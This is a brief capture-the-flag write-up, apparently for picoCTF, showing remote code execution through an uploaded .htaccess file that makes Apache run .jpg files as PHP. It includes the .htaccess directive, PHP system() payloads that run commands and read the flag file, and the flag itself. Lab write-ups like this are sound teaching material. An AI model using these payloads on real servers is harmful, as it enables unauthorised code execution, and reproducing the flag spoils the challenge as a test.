
# Overview
The challenge involved bypassing file upload restrictions on an Apache web server to achieve remote code execution and retrieve the flag.

# Vulnerability
The server allowed uploading a .htaccess file. This made it possible to override Apache’s file handling and force PHP execution on files with non-PHP extensions.

# Exploitation

First, I uploaded a malicious .htaccess file:
```
AddType application/x-httpd-php .jpg
```

Next, I uploaded a file with a fake image extension containing PHP code:
```
<?php system("id"); ?>
```

Because of the .htaccess rule, the server executed the .jpg file as PHP.

# Flag Retrieval
After confirming code execution, I read the flag file using:
```
<?php system("cat /var/www/flag.txt"); ?>
```
# Flag
```
picoCTF{s3rv3r_byp4ss_0c257942}
```
# Conclusion
Allowing .htaccess uploads combined with weak file-type validation led to a file upload bypass and remote code execution.